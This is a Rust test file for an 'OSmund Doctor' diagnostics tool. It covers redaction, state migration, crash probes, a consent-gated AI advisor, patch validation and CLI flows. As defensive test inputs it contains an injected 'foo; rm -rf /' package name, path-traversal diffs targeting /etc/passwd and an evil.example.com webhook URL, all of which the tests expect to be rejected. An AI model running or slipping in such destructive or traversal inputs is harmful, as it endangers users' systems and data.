    assert_eq!(
        decide_webhook_event("hook:main", "abc1234567", 6, false, 10, 1800.0, &store, 3000.0),
        None
    );
    // Count increased by 10, time only +500s (< 1800s) -> throttled
    assert_eq!(
        decide_webhook_event("hook:main", "abc1234567", 11, false, 10, 1800.0, &store, 1500.0),
        None
    );
    // Both delta >= 10 AND time >= 1800s -> milestone fires!
    assert_eq!(
        decide_webhook_event("hook:main", "abc1234567", 11, false, 10, 1800.0, &store, 2900.0),
        Some(WebhookEventKind::ProblemMilestone)
    );

    // JSON & Markdown formatting redact PII
    let findings = vec![DoctorFinding {
        code: "linux-crash:demo".into(),
        severity: Severity::Error,
        summary: "demo crashed for bob@example.com".into(),
        auto_fixable: false,
    }];
    let diag_json = format_diagnostics_json(OsKind::Linux, &findings, &[]);
    assert!(!diag_json.contains("bob@example.com"));
    assert!(parse_json(&diag_json).is_ok());

    let crash = RedactedCrashReport::from_raw(OsKind::Linux, "demo", "token ghp_12345678901234567890");
    let md = format_developer_markdown(OsKind::Linux, &findings, Some(&crash));
    assert!(md.contains("# OSmund Doctor Diagnostic Report"));
    assert!(!md.contains("bob@example.com"));
    assert!(!md.contains("ghp_12345678901234567890"));

    let _ = fs::remove_dir_all(&root);
}

// --------------------------------------------------------------------------- State migration tests

#[test]
fn migration_from_obuntu_is_lossless_non_destructive_and_incremental() {
    let base = temp_dir("migrate");
    let src_root = base.join("obuntu");
    let dst_root = base.join("osmund");
    let src = DoctorPaths::under(&src_root);
    let dst = DoctorPaths::under(&dst_root);

    fs::create_dir_all(src.drafts_dir()).unwrap();
    fs::create_dir_all(&src.config_dir).unwrap();

    // Populate realistic legacy obuntu-doctor state (matching live schema)
    let problems_json = r#"{"version":1,"problems":{"4a5e5954db":{"id":"4a5e5954db","first_seen":1798053622.5,"count":49,"status":"new","fixes_applied":[],"reports":[],"kind":"crash","title":"gfxtest stopped unexpectedly","subject":"gfxtest","unit":"t3code-claude-1c2257a4.scope","origin":{"origin":"third-party","component":"gfxtest","path":"/opt/zen/gfxtest","package":""},"source":"coredump","last_seen":1798094380.5,"evidence":{"program":"gfxtest","signal":"SIGSEGV"}},"66a520d2b6":{"id":"66a520d2b6","first_seen":1798069212.0,"count":1,"status":"fixed","fixes_applied":[{"id":"restart-unit"}],"reports":[],"kind":"task","title":"Installing failed","subject":"Installing","unit":"","origin":{"origin":"obuntu","component":"obuntu","path":"","package":""},"source":"task","last_seen":1798069212.0,"evidence":{"exit code":"1"}}},"meta":{"held":0,"hook:t3-doctor-router":{"4a5e5954db":{"count":49,"ts":1798094380.5}}}}"#;
    let router_seen_json = r#"{
  "00170ba308": {
    "count": 1,
    "last_app": "podman healthcheck",
    "last_pid": null,
    "note": "grouped flood",
    "routed_at": "2026-12-23T19:15:38Z",
    "synced_at": "2026-12-23T19:16:20Z",
    "target": "import:claudeAgent:test-thread"
  },
  "005e4bcc6a": {
    "count": 2,
    "last_pid": "501816",
    "resolution": "installed missing dep",
    "resolved_at": "2026-12-21T18:37:03Z",
    "suppressed_reason": "resolved-upstream"
  }
}"#;
    let draft_text = "# Issue draft for 4a5e5954db\n";
    let config_text = r#"{"enabled": true, "notify": true, "keep_days": 45}"#;
    let hooks_text = r#"{"webhooks": [{"name": "t3-doctor-router", "url": "http://127.0.0.1:9999/hook", "secret": "s3cr3t", "enabled": true}], "commands": []}"#;

    fs::write(src.problems_file(), problems_json).unwrap();
    fs::write(&src.router_seen_file, router_seen_json).unwrap();
    fs::write(src.drafts_dir().join("4a5e5954db.issue.md"), draft_text).unwrap();
    fs::write(src.config_file(), config_text).unwrap();
    fs::write(&src.hooks_file, hooks_text).unwrap();

    // 1. Dry run leaves destination completely untouched
    let dry = migrate_from_obuntu(
        &src,
        &dst,
        &MigrationOptions {
            dry_run: true,
            ..Default::default()
        },
    )
    .expect("dry run");
    assert!(dry.dry_run);
    assert!(dry.source_untouched);
    assert_eq!(dry.source_problems_found, 2);
    assert_eq!(dry.problems_added, 2);
    assert_eq!(dry.source_router_seen_found, 2);
    assert_eq!(dry.router_seen_added, 2);
    assert_eq!(dry.drafts_copied, 1);
    assert!(dry.config_migrated);
    assert!(dry.hooks_migrated);
    assert!(!dst.problems_file().exists());
    assert!(!dst.router_seen_file.exists());

    // 2. Real migration copies everything cleanly
    let live = migrate_from_obuntu(&src, &dst, &MigrationOptions::default()).expect("migrate");
    assert!(!live.dry_run);
    assert!(live.source_untouched);
    assert_eq!(live.problems_added, 2);
    assert_eq!(live.router_seen_added, 2);
    assert_eq!(live.meta_keys_added, 2);
    assert!(dst.migration_marker_file().is_file());

    // Source files MUST be byte-for-byte untouched
    assert_eq!(fs::read_to_string(src.problems_file()).unwrap(), problems_json);
    assert_eq!(fs::read_to_string(&src.router_seen_file).unwrap(), router_seen_json);

    // Destination has 100% lossless history
    let dst_store = ProblemStore::new(dst.clone());
    assert_eq!(dst_store.all().len(), 2);
    assert_eq!(
        dst_store.get("4a5e5954db").unwrap().get_i64("count"),
        Some(49)
    );
    assert_eq!(dst_store.load_config().keep_days, 45);
    assert_eq!(
        fs::read_to_string(dst.drafts_dir().join("4a5e5954db.issue.md")).unwrap(),
        draft_text
    );

    let migrated_router = parse_json(&fs::read_to_string(&dst.router_seen_file).unwrap()).unwrap();
    let r_obj = migrated_router.as_object().unwrap();
    assert_eq!(r_obj.len(), 2);
    assert_eq!(
        r_obj
            .get_object("005e4bcc6a")
            .unwrap()
            .get_str("resolution"),
        Some("installed missing dep")
    );
    assert_eq!(
        r_obj
            .get_object("00170ba308")
            .unwrap()
            .get_str("target"),
        Some("import:claudeAgent:test-thread")
    );

    // 3. Incremental re-migration: mark problem fixed in OSmund AND bump count in Obuntu
    dst_store.update("4a5e5954db", vec![("status", JsonValue::from("fixed"))]);
    let updated_src_problems = problems_json.replace("\"count\":49", "\"count\":55");
    fs::write(src.problems_file(), updated_src_problems).unwrap();

    let rerun = migrate_from_obuntu(&src, &dst, &MigrationOptions::default()).expect("re-migrate");
    assert_eq!(rerun.problems_added, 0);
    assert_eq!(rerun.problems_merged, 2);
    assert!(!rerun.config_migrated);
    assert!(!rerun.hooks_migrated);

    // OSmund keeps its newer "fixed" status while picking up the higher count 55!
    let merged = dst_store.get("4a5e5954db").unwrap();
    assert_eq!(merged.get_str("status"), Some("fixed"));
    assert_eq!(merged.get_i64("count"), Some(55));

    // 4. Same-path guard refuses to overwrite source
    assert!(migrate_from_obuntu(&src, &src, &MigrationOptions::default()).is_err());

    let _ = fs::remove_dir_all(&base);
}

#[test]
fn redactor_config_ignores_short_and_safe_names() {
    let r = Redactor::new(RedactorConfig {
        private_names: vec!["ab".into(), "root".into(), "osmund".into(), "SecretHost".into()],
    });
    let out = r.redact("ab root osmund SecretHost");
    assert_eq!(out, "ab root osmund <name>");
}

#[test]
fn linux_probe_handles_coredumpctl_and_no_coredump_fallback() {
    let mut unit_crash = JsonObject::new();
    unit_crash.insert("MESSAGE_ID", JsonValue::from(MSG_UNIT_FAILURE));
    unit_crash.insert("USER_UNIT", JsonValue::from("osmund-agent.service"));
    unit_crash.insert("_UID", JsonValue::from("1000"));
    unit_crash.insert("UNIT_RESULT", JsonValue::from("core-dump"));
    unit_crash.insert("MESSAGE", JsonValue::from("osmund-agent.service: Failed with result 'core-dump'."));

    let probe = LinuxSystemdProbe::new(LinuxProbeInput {
        self_uid: 1000,
        coredump_available: false,
        failed_user_units_output: String::new(),
        failed_system_units_output: String::new(),
        journal_json_lines: vec![JsonValue::Object(unit_crash).to_compact_string()],
        coredumpctl_output: "Mon 2026-12-29 14:10:01 UTC 9876 1000 1000 SIGSEGV present /usr/local/bin/osmund-gui 2.1M\n".into(),
        redactor: Redactor::default(),
    });
    let events = probe.collect_events();
    assert_eq!(events.len(), 2);
    assert!(events.iter().any(|e| e.kind == "crash" && e.subject == "osmund-agent"));
    assert!(events.iter().any(|e| e.source == "coredumpctl" && e.subject == "osmund-gui" && e.origin.origin == "osmund"));
}

#[test]
fn playbooks_reject_injection_and_support_finalrd_root_perms() {
    // Injection attempt in package name must be rejected
    let bad_pkg = PlaybookContext {
        os: OsKind::Linux,
        kind: "crash".into(),
        subject: "app".into(),
        package: "foo; rm -rf /".into(),
        dpkg_verify_failed: true,
        ..Default::default()
    };
    assert!(propose_playbooks(&bad_pkg).is_empty());

    // finalrd root perms drift proposes reversible fix
    let finalrd = PlaybookContext {
        os: OsKind::Linux,
        kind: "unit".into(),
        subject: "finalrd.service".into(),
        unit: "finalrd.service".into(),
        scope: "system".into(),
        log_text: "Detected unsafe path transition / (owned by 1000)".into(),
        root_stat_owner_mode: Some(("1000:1000".into(), "775".into())),
        ..Default::default()
    };
    let plans = propose_playbooks(&finalrd);
    let fp = plans
        .iter()
        .find(|p| p.id == "finalrd-root-perms")
        .expect("finalrd-root-perms plan");
    let undo = fp.undo.as_ref().and_then(UndoAction::to_steps).expect("undo");
    assert_eq!(
        undo[0],
        vec!["pkexec", "bash", "-c", "chown \"$1\" / && chmod \"$2\" /", "_", "1000:1000", "0775"]
    );
}

#[test]
fn windows_probe_accepts_single_object_json_and_bugcheck() {
    let single = r#"{
      "LogName": "System",
      "ProviderName": "Microsoft-Windows-WER-SystemErrorReporting",
      "Id": 1001,
      "LevelDisplayName": "Critical",
      "TimeCreated": "2026-12-29T15:00:00Z",
      "Message": "The computer has rebooted from a bugcheck. The bugcheck was: 0x000000ef"
    }"#;
    let probe =
        WindowsEventLogProbe::from_powershell_json(single, Redactor::default()).expect("parse");
    let events = probe.collect_events();
    assert_eq!(events.len(), 1);
    assert_eq!(events[0].finding_code, "win-bugcheck");
    assert_eq!(events[0].severity, Severity::Critical);
}

// --------------------------------------------------------------------------- Context & AI advisor tests

#[test]
fn context_builder_collects_redacted_sections_apt_history_and_caps_total() {
    use crate::context::{
        ai_explain, ai_preview, build_context, format_utc_ymd_hm, parse_apt_history,
        parse_iso_datetime, utc_datetime_to_unix, AiAdvisor, AiRoute, ContextBuildOptions,
        CAP_TOTAL,
    };

    let ts = utc_datetime_to_unix(2026, 12, 29, 14, 30, 0).expect("valid utc");
    assert_eq!(format_utc_ymd_hm(ts), "2026-12-29 14:30 UTC");
    assert_eq!(parse_iso_datetime("2026-12-29 14:30:00"), Some(ts));

    let apt_log = "\
Start-Date: 2026-12-29  12:00:00
Commandline: apt-get upgrade -y
Upgrade: osmund-bar:amd64 (0.1.0-1, 0.1.0-2), libc6:amd64 (2.40-1, 2.40-2)
Install: cpio:amd64 (2.15)
End-Date: 2026-12-29  12:01:00\n\n";
    let changes = parse_apt_history(apt_log, ts, 3.0);
    assert_eq!(changes.len(), 1);
    assert_eq!(changes[0].upgraded.len(), 2);
    assert_eq!(changes[0].upgraded[0].pkg, "osmund-bar");
    assert_eq!(changes[0].upgraded[0].old, "0.1.0-1");
    assert_eq!(changes[0].upgraded[0].new, "0.1.0-2");
    assert_eq!(changes[0].installed, vec!["cpio"]);

    let root = temp_dir("context");
    let hist = root.join("history.log");
    let rel = root.join("release");
    fs::write(&hist, apt_log).unwrap();
    fs::write(&rel, "OSMUND_VERSION=\"0.2.0\"\nOSMUND_BASE_OS=\"Ubuntu 26.04 LTS\"\n").unwrap();

    let mut ev = JsonObject::new();
    ev.insert("pid", JsonValue::from("4242"));
    ev.insert("signal", JsonValue::from("SIGSEGV"));
    ev.insert("scope", JsonValue::from("user"));
    ev.insert("message", JsonValue::from("crashed for alice@osmund.uk with ghp_123456"));

    let mut origin = JsonObject::new();
    origin.insert("origin", JsonValue::from("osmund"));
    origin.insert("component", JsonValue::from("osmund-bar"));
    origin.insert("package", JsonValue::from("osmund-bar"));

    let mut prob = JsonObject::new();
    prob.insert("id", JsonValue::from("deadbeef01"));
    prob.insert("kind", JsonValue::from("crash"));
    prob.insert("subject", JsonValue::from("osmund-bar"));
    prob.insert("unit", JsonValue::from("osmund-bar.service"));
    prob.insert("title", JsonValue::from("osmund-bar stopped unexpectedly"));
    prob.insert("count", JsonValue::Int(2));
    prob.insert("evidence", JsonValue::Object(ev));
    prob.insert("origin", JsonValue::Object(origin));

    let fake_run = |argv: &[&str]| -> String {
        match argv.first().copied().unwrap_or("") {
            "coredumpctl" => "Signal: 11 (SEGV)\nExecutable: /usr/local/bin/osmund-bar\nStack trace of thread 4242:\n#0 0x100 bar_render (osmund-bar + 0x10)\n".into(),
            "systemctl" => "ActiveState=failed\nResult=core-dump\nLoadState=loaded\n".into(),
            "journalctl" => "Dec 29 14:29:00 host osmund-bar[4242]: token sk-secret999 failed\n".repeat(40),
            "uname" => "6.14.0-osmund\n".into(),
            "dpkg-query" => "0.1.0-2\n".into(),
            _ => String::new(),
        }
    };

    let redactor = Redactor::default();
    let ctx = build_context(
        &prob,
        &fake_run,
        &ContextBuildOptions {
            os: OsKind::Linux,
            history_path: &hist,
            release_path: &rel,
            now_unix: Some(ts),
            redactor: &redactor,
        },
    );

    let total_chars: usize = ctx.sections.iter().map(|s| s.text.chars().count()).sum();
    assert!(total_chars <= CAP_TOTAL);
    let md = ctx.render_markdown();
    assert!(md.contains("Backtrace (top frames)"));
    assert!(md.contains("Service state"));
    assert!(md.contains("Recent changes"));
    assert!(md.contains("6.14.0-osmund"));
    assert!(!md.contains("alice@osmund.uk"));
    assert!(!md.contains("ghp_123456"));
    assert!(!md.contains("sk-secret999"));

    // Local-first AI advisor with cloud consent gate
    struct FakeCloudAi {
        local: bool,
    }
    impl AiAdvisor for FakeCloudAi {
        fn route(&self) -> AiRoute {
            AiRoute {
                ok: true,
                local: self.local,
                provider: if self.local { "ollama" } else { "cloud" }.into(),
                model: "test-model".into(),
                label: "Test AI".into(),
                note: "Cloud consent required".into(),
            }
        }
        fn explain(&self, _prompt: &str, _sys: &str, _r: &AiRoute) -> Result<(String, String), String> {
            Ok(("Likely null deref for bob@example.com".into(), "test-backend".into()))
        }
    }

    let store = ProblemStore::new(DoctorPaths::under(&root));
    let mut store_ev = JsonObject::new();
    store_ev.insert("fp", JsonValue::from("deadbeef01"));
    store_ev.insert("kind", JsonValue::from("crash"));
    store_ev.insert("subject", JsonValue::from("osmund-bar"));
    store_ev.insert("title", JsonValue::from("osmund-bar stopped unexpectedly"));
    store.record(&store_ev, Some(ts)).unwrap();

    let mut diag = JsonObject::new();
    diag.insert("context", ctx.sections_json());
    let updated = store
        .update_at("deadbeef01", vec![("diagnosis", JsonValue::Object(diag))], ts)
        .unwrap();

    let cloud_ai = FakeCloudAi { local: false };
    let pv = ai_preview(&ctx.sections_json(), &cloud_ai, &redactor);
    assert!(pv.get_str("text").unwrap().contains("Question:"));
    // Without allow_cloud -> blocked with needs_consent = true
    let blocked = ai_explain(&updated, &store, &cloud_ai, &redactor, false, None);
    assert_eq!(blocked.get_bool("ok"), Some(false));
    assert_eq!(blocked.get_bool("needs_consent"), Some(true));
    // With allow_cloud -> succeeds and redacts AI answer too
    let allowed = ai_explain(&updated, &store, &cloud_ai, &redactor, true, None);
    assert_eq!(allowed.get_bool("ok"), Some(true));
    assert!(!allowed.get_str("answer").unwrap().contains("bob@example.com"));

    let _ = fs::remove_dir_all(&root);
}

// --------------------------------------------------------------------------- Report, policy & patch guardrails

#[test]
fn report_drafts_bundles_managed_policy_and_patch_guardrails() {
    use crate::report::{
        developer_bundle, draft_issue, draft_upstream, reporting_allowed_from, validate_patch,
        OSMUND_REPO,
    };

    // Managed policy blocking reports
    let mut ai_cfg = JsonObject::new();
    ai_cfg.insert("allow_problem_reports", JsonValue::Bool(false));
    let mut managed = JsonObject::new();
    managed.insert("managed", JsonValue::Bool(true));
    managed.insert("org", JsonValue::from("Acme UK Ltd"));
    managed.insert("ai", JsonValue::Object(ai_cfg));
    let (ok, why) = reporting_allowed_from(Some(&managed));
    assert!(!ok);
    assert!(why.contains("Acme UK Ltd"));
    assert!(reporting_allowed_from(None).0);

    // Issue draft & bundle redaction
    let mut org = JsonObject::new();
    org.insert("origin", JsonValue::from("osmund"));
    org.insert("component", JsonValue::from("osmund-mcp"));
    org.insert("package", JsonValue::from("osmund-mcp"));
    let mut ev = JsonObject::new();
    ev.insert("signal", JsonValue::from("SIGABRT"));
    ev.insert("message", JsonValue::from("panic for alice@osmund.uk"));
    let mut prob = JsonObject::new();
    prob.insert("id", JsonValue::from("cafe001234"));
    prob.insert("os", JsonValue::from("linux"));
    prob.insert("kind", JsonValue::from("crash"));
    prob.insert("subject", JsonValue::from("osmund-mcp"));
    prob.insert("title", JsonValue::from("osmund-mcp crashed"));
    prob.insert("count", JsonValue::Int(3));
    prob.insert("first_seen", JsonValue::Float(1_798_550_000.0));
    prob.insert("last_seen", JsonValue::Float(1_798_551_000.0));
    prob.insert("origin", JsonValue::Object(org));
    prob.insert("evidence", JsonValue::Object(ev));

    let r = Redactor::default();
    let issue = draft_issue(&prob, None, &r);
    assert_eq!(issue.repo, OSMUND_REPO);
    assert_eq!(issue.hash.len(), 16);
    assert!(!issue.body.contains("alice@osmund.uk"));

    let fake_dpkg = |argv: &[&str]| -> String {
        if argv.first() == Some(&"dpkg-query") {
            "firefox\thttps://mozilla.org\tUbuntu Developers\n".into()
        } else {
            String::new()
        }
    };
    let upstream = draft_upstream(&prob, &fake_dpkg, None, &r);
    assert!(upstream.repo.is_empty());
    assert!(upstream
        .upstream
        .as_ref()
        .unwrap()
        .url
        .contains("bugs.launchpad.net"));

    let bundle_md = developer_bundle(&prob, None, upstream.upstream.as_ref(), &r);
    assert!(bundle_md.contains("# OSmund Doctor report:"));
    assert!(!bundle_md.contains("alice@osmund.uk"));

    // Patch validation guardrails
    let good_diff = "\
--- a/core/crates/osmund-doctor-core/src/lib.rs
+++ b/core/crates/osmund-doctor-core/src/lib.rs
@@ -1,2 +1,2 @@
-old line
+new line
";
    let v_good = validate_patch(good_diff);
    assert!(v_good.valid);
    assert_eq!(v_good.files, vec!["core/crates/osmund-doctor-core/src/lib.rs"]);

    // Reject path traversal, /dev/null new files, and binary patches
    assert!(!validate_patch("--- a/core/../etc/passwd\n+++ b/core/../etc/passwd\n+x\n").valid);
    assert!(!validate_patch("--- /dev/null\n+++ b/core/new.rs\n+x\n").valid);
    assert!(!validate_patch("--- a/core/a.rs\n+++ b/core/a.rs\nGIT binary patch\n").valid);
    assert!(!validate_patch("--- a/site/index.html\n+++ b/site/index.html\n+x\n").valid);
}

// --------------------------------------------------------------------------- Event ingestion, folding, calm notifier & hooks dispatch

#[test]
fn ingest_folds_crash_and_unit_enforces_calm_notify_and_dispatches_hooks() {
    use crate::ingest::{event_from_notification, event_from_task, ingest_event, ingest_journal_stream, DoctorNotifier};
    use crate::webhook::{dispatch_hooks, test_hooks, HookTransport, HooksConfig, WebhookEndpoint};
    use std::collections::HashMap;
    use std::io::Cursor;

    struct RecNotifier {
        popups: Vec<(String, String, String)>,
    }
    impl DoctorNotifier for RecNotifier {
        fn show(&mut self, title: &str, body: &str, pid: &str) {
            self.popups.push((title.into(), body.into(), pid.into()));
        }
    }

    type PostedWebhook = (String, Vec<(String, String)>, Vec<u8>);
    struct FakeTransport {
        posts: Vec<PostedWebhook>,
        cmds: Vec<(Vec<String>, HashMap<String, String>)>,
    }
    impl HookTransport for FakeTransport {
        fn post_webhook(&mut self, url: &str, headers: &[(String, String)], body: &[u8]) -> Result<u16, String> {
            self.posts.push((url.into(), headers.to_vec(), body.to_vec()));
            Ok(200)
        }
        fn spawn_command(&mut self, argv: &[String], extra_env: &HashMap<String, String>) -> Result<(), String> {
            self.cmds.push((argv.to_vec(), extra_env.clone()));
            Ok(())
        }
    }

    let root = temp_dir("ingest");
    let paths = DoctorPaths::under(&root);
    let store = ProblemStore::new(paths.clone());

    let mut hooks_cfg = HooksConfig::default();
    hooks_cfg
        .add_webhook(WebhookEndpoint {
            name: "router".into(),
            url: "https://hooks.osmund.uk/v1/secret-tok".into(),
            secret: "hmac-secret".into(),
            enabled: true,
            min_repeat_delta: 10,
            min_repeat_seconds: 1800,
            legacy_compat: true,
        })
        .unwrap();
    hooks_cfg.commands.push(vec!["/usr/local/bin/notify-hook".into()]);
    hooks_cfg.save(&paths.hooks_file).unwrap();

    // Cleartext remote HTTP webhook refused
    assert!(hooks_cfg
        .add_webhook(WebhookEndpoint {
            name: "bad".into(),
            url: "http://evil.example.com/hook".into(),
            secret: String::new(),
            enabled: true,
            min_repeat_delta: 10,
            min_repeat_seconds: 1800,
            legacy_compat: false,
        })
        .is_err());

    let mut notifier = RecNotifier { popups: Vec::new() };
    let mut transport = FakeTransport {
        posts: Vec::new(),
        cmds: Vec::new(),
    };

    // Quiet notification & task events do NOT trigger desktop popups
    let notif_ev = event_from_notification(OsKind::Linux, "Sync warning", "details", "osmund-sync", &Redactor::default());
    let out_n = ingest_event(&notif_ev, &store, Some(&mut notifier), |p, is_new| {
        let _ = dispatch_hooks(p, is_new, OsKind::Linux, &store, Some(1000.0), &mut transport);
    }, Some(1000.0)).unwrap();
    assert!(!out_n.notified);
    assert!(notifier.popups.is_empty());
    assert_eq!(transport.posts.len(), 1);
    assert_eq!(transport.cmds.len(), 1);
    assert_eq!(
        transport.cmds[0].1.get("OSMUND_DOCTOR_EVENT").map(String::as_str),
        Some("problem.new")
    );

    let task_ev = event_from_task(OsKind::Linux, "Installing theme", "exit 1", Some(1), &Redactor::default());
    let out_t = ingest_event(&task_ev, &store, Some(&mut notifier), |_, _| {}, Some(1005.0)).unwrap();
    assert!(!out_t.notified);

    // Calm notification rate limit: 2 popups in 10 minutes, 3rd folds into "1 more problems found"
    for i in 1..=4 {
        let mut ev = event_from_notification(OsKind::Linux, &format!("Crash {i}"), "", &format!("app{i}"), &Redactor::default());
        ev.quiet = false;
        ev.kind = "crash".into();
        ev.fp = fingerprint("crash", &format!("app{i}"), "SIGSEGV");
        let _ = ingest_event(&ev, &store, Some(&mut notifier), |_, _| {}, Some(2000.0 + i as f64));
    }
    assert_eq!(notifier.popups.len(), 3);
    assert_eq!(notifier.popups[2].0, "1 more problems found");

    // Journal stream ingestion + crash+unit folding
    let mut crash_line = JsonObject::new();
    crash_line.insert("MESSAGE_ID", JsonValue::from(MSG_COREDUMP));
    crash_line.insert("COREDUMP_SIGNAL_NAME", JsonValue::from("SIGSEGV"));
    crash_line.insert("COREDUMP_UID", JsonValue::from("1000"));
    crash_line.insert("COREDUMP_COMM", JsonValue::from("widgetd"));
    crash_line.insert("COREDUMP_USER_UNIT", JsonValue::from("widgetd.service"));

    let mut unit_line = JsonObject::new();
    unit_line.insert("MESSAGE_ID", JsonValue::from(MSG_UNIT_FAILURE));
    unit_line.insert("USER_UNIT", JsonValue::from("widgetd.service"));
    unit_line.insert("_UID", JsonValue::from("1000"));
    unit_line.insert("UNIT_RESULT", JsonValue::from("core-dump"));

    let stream = format!(
        "not-json\n{}\n{}\n",
        JsonValue::Object(crash_line).to_compact_string(),
        JsonValue::Object(unit_line).to_compact_string()
    );
    let count = ingest_journal_stream(
        Cursor::new(stream.as_bytes()),
        1000,
        true,
        Redactor::default(),
        &store,
        Some(&mut notifier),
        |_, _| {},
    );
    // Unit failure folded into crash -> only 1 ingested!
    assert_eq!(count, 1);

    // test_hooks delivers problem.test
    let test_res = test_hooks(None, Some("router"), &paths.hooks_file, OsKind::Linux, &mut transport);
    assert_eq!(test_res.len(), 1);
    assert!(test_res[0].ok);

    let _ = fs::remove_dir_all(&root);
}

// --------------------------------------------------------------------------- Rollback playbooks & full CLI end-to-end

#[test]
fn rollback_playbooks_propose_package_downgrade_and_snapshot() {
    use crate::context::{PackageChange, PackageUpgrade};
    use crate::playbooks::parse_snapshots;

    let snap_table = "\
  # | Type   | Pre # | Date                | User | Cleanup | Description
----+--------+-------+---------------------+------+---------+------------
  0 | single |       |                     | root |         | current
 12 | pre    |       | 2026-12-28 08:00:00 UTC | root | number  | before upgrade
 14 | post   |    12 | 2026-12-29 10:00:00 UTC | root | number  | after upgrade
";
    let snaps = parse_snapshots(snap_table);
    assert_eq!(snaps.len(), 2);
    assert_eq!(snaps[0].id, 12);

    let update_ts = crate::context::utc_datetime_to_unix(2026, 12, 29, 9, 0, 0).unwrap();
    let ctx = PlaybookContext {
        os: OsKind::Linux,
        kind: "crash".into(),
        subject: "osmund-bar".into(),
        package: "osmund-bar".into(),
        first_seen_unix: update_ts + 3600.0,
        recent_changes: vec![PackageChange {
            ts: update_ts,
            date: "2026-12-29 09:00:00".into(),
            command: "apt-get upgrade".into(),
            upgraded: vec![PackageUpgrade {
                pkg: "osmund-bar".into(),
                old: "0.1.0-1".into(),
                new: "0.1.0-2".into(),
            }],
            installed: vec![],
            removed: vec![],
        }],
        available_apt_policy: "  0.1.0-2 500\n  0.1.0-1 500\n".into(),
        snapshots: snaps,
        ..Default::default()
    };

    let plans = propose_playbooks(&ctx);
    let pkg_rb = plans
        .iter()
        .find(|p| p.id == "rollback-package-osmund-bar")
        .expect("package rollback");
    assert!(pkg_rb.is_reversible());
    let undo = pkg_rb.undo.as_ref().and_then(UndoAction::to_steps).unwrap();
    assert!(undo[0].iter().any(|a| a == "osmund-bar=0.1.0-2"));

    let snap_rb = plans
        .iter()
        .find(|p| p.id == "rollback-snapshot")
        .expect("snapshot rollback");
    assert_eq!(snap_rb.risk, RiskLevel::Medium);
    assert!(snap_rb.steps[0].iter().any(|a| a == "12"));
}

#[test]
fn cli_end_to_end_covers_record_list_show_diagnose_fix_report_hook_pause_focus_and_forget() {
    use crate::cli::{run_cli, CliContext};
    use crate::context::OfflineNoAiAdvisor;
    use crate::ingest::NoopNotifier;
    use crate::webhook::HookTransport;
    use std::collections::HashMap;

    struct DummyTransport;
    impl HookTransport for DummyTransport {
        fn post_webhook(&mut self, _u: &str, _h: &[(String, String)], _b: &[u8]) -> Result<u16, String> {
            Ok(204)
        }
        fn spawn_command(&mut self, _a: &[String], _e: &HashMap<String, String>) -> Result<(), String> {
            Ok(())
        }
    }

    let root = temp_dir("cli-e2e");
    let paths = DoctorPaths::under(&root);
    let legacy = DoctorPaths::under(&root.join("legacy"));
    let rt_dir = root.join("runtime");
    fs::create_dir_all(&rt_dir).unwrap();
    let store = ProblemStore::new(paths);
    let redactor = Redactor::default();
    let advisor = OfflineNoAiAdvisor;
    let fake_run = |argv: &[&str]| -> String {
        match argv.first().copied().unwrap_or("") {
            "systemctl" if argv.contains(&"is-active") => "active\n".into(),
            "systemctl" => "ActiveState=failed\nLoadState=loaded\nResult=exit-code\n".into(),
            "uname" => "6.14.0-osmund\n".into(),
            _ => String::new(),
        }
    };
    let policy = || (true, String::new());

    let run_one = |argv: &[&str], store: &ProblemStore| -> (i32, String, String) {
        let mut out = Vec::new();
        let mut err = Vec::new();
        let mut transport = DummyTransport;
        let mut notifier = NoopNotifier;
        let mut exec = |_step: &[String]| (0, "restarted ok".to_string());
        let mut ctx = CliContext {
            os: OsKind::Linux,
            store,
            legacy_source: &legacy,
            redactor: &redactor,
            run_cmd: &fake_run,
            exec_step: &mut exec,
            advisor: &advisor,
            transport: &mut transport,
            notifier: &mut notifier,
            reporting_policy: &policy,
            history_path: &root.join("no-history"),
            release_path: &root.join("no-release"),
            home_dir: root.clone(),
            runtime_dir: Some(rt_dir.clone()),
            out: &mut out,
            err: &mut err,
        };
        let args: Vec<String> = argv.iter().map(|s| (*s).to_string()).collect();
        let code = run_cli(&args, &mut ctx);
        (
            code,
            String::from_utf8_lossy(&out).into_owned(),
            String::from_utf8_lossy(&err).into_owned(),
        )
    };

    // 1. Record a unit failure directly into store & a task via CLI
    let (c, id_out, _) = run_one(&["record", "--source", "task", "--title", "Apply theme", "--code", "1"], &store);
    assert_eq!(c, 0);
    let task_id = id_out.trim().to_string();
    assert_eq!(task_id.len(), 10);

    // 2. list --json & show --json
    let (c, list_out, _) = run_one(&["list", "--json"], &store);
    assert_eq!(c, 0);
    assert!(list_out.contains(&task_id));

    let (c, show_out, _) = run_one(&["show", &task_id[..5], "--json"], &store);
    assert_eq!(c, 0);
    assert!(show_out.contains("Apply theme failed"));

    // 3. diagnose --preview --json & report --json & report --bundle
    let (c, diag_out, _) = run_one(&["diagnose", &task_id, "--preview", "--json"], &store);
    assert_eq!(c, 0);
    assert!(diag_out.contains("\"ai_preview\""));

    let (c, rep_out, _) = run_one(&["report", &task_id, "--json"], &store);
    assert_eq!(c, 0);
    assert!(rep_out.contains("osmund-os/osmund"));

    let bundle_path = root.join("bundle.md");
    let (c, _, _) = run_one(&["report", &task_id, "--bundle", "--out", bundle_path.to_str().unwrap()], &store);
    assert_eq!(c, 0);
    assert!(fs::read_to_string(&bundle_path).unwrap().contains("# OSmund Doctor report:"));

    // 4. Unit problem -> fix refuses without --yes, succeeds with --yes
    let unit_fp = fingerprint("unit", "osmund-mcp.service", "exit-code");
    let mut unit_ev = JsonObject::new();
    unit_ev.insert("fp", JsonValue::from(unit_fp.as_str()));
    unit_ev.insert("kind", JsonValue::from("unit"));
    unit_ev.insert("subject", JsonValue::from("osmund-mcp.service"));
    unit_ev.insert("unit", JsonValue::from("osmund-mcp.service"));
    unit_ev.insert("title", JsonValue::from("osmund-mcp failed"));
    let mut ev_map = JsonObject::new();
    ev_map.insert("scope", JsonValue::from("user"));
    unit_ev.insert("evidence", JsonValue::Object(ev_map));
    store.record(&unit_ev, None).unwrap();

    let (c_refused, _, _) = run_one(&["fix", &unit_fp, "restart-unit"], &store);
    assert_eq!(c_refused, 2);

    let (c_ok, fix_out, _) = run_one(&["fix", &unit_fp, "restart-unit", "--yes", "--json"], &store);
    assert_eq!(c_ok, 0);
    assert!(fix_out.contains("\"ok\": true"));
    assert_eq!(store.get(&unit_fp).unwrap().get_str("status"), Some("fixed"));

    // 4b. Corrupt-cache crash -> reversible fix + undo round-trip
    fs::create_dir_all(root.join(".cache").join("mywidget")).unwrap();
    let cache_fp = fingerprint("crash", "mywidget", "SIGABRT");
    let mut cache_ev = JsonObject::new();
